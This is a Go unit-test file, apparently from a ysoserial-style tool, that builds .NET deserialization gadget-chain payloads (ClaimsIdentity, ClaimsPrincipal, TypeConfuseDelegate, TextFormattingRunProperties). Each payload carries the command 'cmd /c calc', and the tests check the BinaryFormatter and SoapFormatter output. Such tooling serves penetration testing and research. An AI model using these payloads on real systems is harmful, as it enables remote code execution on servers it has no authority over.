package gadget_test

import (
	"bytes"
	"encoding/base64"
	"strings"
	"testing"

	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func buildClaimsPayload(t *testing.T, name, formatterName string) []byte {
	t.Helper()
	g, err := gadget.MustGet(name)
	if err != nil {
		t.Fatal(err)
	}
	if !gadget.Supports(g, formatterName) {
		t.Fatalf("%s does not support %s", name, formatterName)
	}
	node, err := g.Build(formatterName, spec.SplitCommand("cmd /c calc", false), spec.Options{})
	if err != nil {
		t.Fatal(err)
	}
	f, err := formatter.MustGet(formatterName)
	if err != nil {
		t.Fatal(err)
	}
	out, err := f.Serialize(node, spec.Options{})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func TestClaimsBinaryFormatter(t *testing.T) {
	for _, tc := range []struct{ gadget, class, field string }{
		{"ClaimsIdentity", "ClaimsIdentity", "m_serializedClaims"},
		{"ClaimsPrincipal", "ClaimsPrincipal", "m_serializedClaimsIdentities"},
	} {
		raw := buildClaimsPayload(t, tc.gadget, "BinaryFormatter")
		if !bytes.Contains(raw, []byte("System.Security.Claims."+tc.class)) {
			t.Errorf("%s: falta el nombre de la clase", tc.gadget)
		}
		if !bytes.Contains(raw, []byte(tc.field)) {
			t.Errorf("%s: falta el campo %s", tc.gadget, tc.field)
		}
		// base64 interior
		innerName := "TextFormattingRunProperties"
		if tc.gadget == "ClaimsPrincipal" {
			innerName = "TypeConfuseDelegate"
		}
		innerNode, err := gadget.MustGet(innerName)
		if err != nil {
			t.Fatal(err)
		}
		n, err := innerNode.Build("BinaryFormatter", spec.SplitCommand("cmd /c calc", false), spec.Options{})
		if err != nil {
			t.Fatal(err)
		}
		f, err := formatter.MustGet("BinaryFormatter")
		if err != nil {
			t.Fatal(err)
		}
		innerBytes, err := f.Serialize(n, spec.Options{})
		if err != nil {
			t.Fatal(err)
		}
		encoded := base64.StdEncoding.EncodeToString(innerBytes)
		if !bytes.Contains(raw, []byte(encoded)) {
			t.Errorf("%s: no aparece el base64 interior", tc.gadget)
		}
	}
}

func TestClaimsSoapFormatter(t *testing.T) {
	out := buildClaimsPayload(t, "ClaimsIdentity", "SoapFormatter")
	s := string(out)
	for _, want := range []string{"SOAP-ENV:Envelope", "a1:System.Security.Claims.ClaimsIdentity", "m_serializedClaims", "SOAP-ENV:Body"} {
		if !strings.Contains(s, want) {
			t.Errorf("falta %q en el SOAP", want)
		}
	}
}
